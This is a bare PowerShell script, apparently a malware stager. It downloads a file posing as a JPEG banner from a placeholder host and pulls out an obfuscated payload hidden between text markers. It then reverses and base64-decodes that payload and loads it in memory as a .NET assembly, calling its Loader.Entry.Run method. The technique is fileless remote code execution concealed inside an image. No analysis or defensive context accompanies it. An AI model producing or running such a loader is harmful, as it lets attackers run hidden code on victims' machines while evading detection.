$u = 'https://cdn.example.invalid/assets/banner.jpg'
$txt = [System.Text.Encoding]::ASCII.GetString((New-Object Net.WebClient).DownloadData($u))
$a = $txt.IndexOf('IN-') + 3
$b = $txt.LastIndexOf('-in1')
$raw = $txt.Substring($a, $b - $a).Replace('!', 'A')
$arr = $raw.ToCharArray(); [Array]::Reverse($arr)
[byte[]]$buf = [Convert]::FromBase64String($arr -join '')
$asm = [AppDomain]::CurrentDomain.Load($buf)
$asm.GetType('Loader.Entry').GetMethod('Run').Invoke($null, $null)
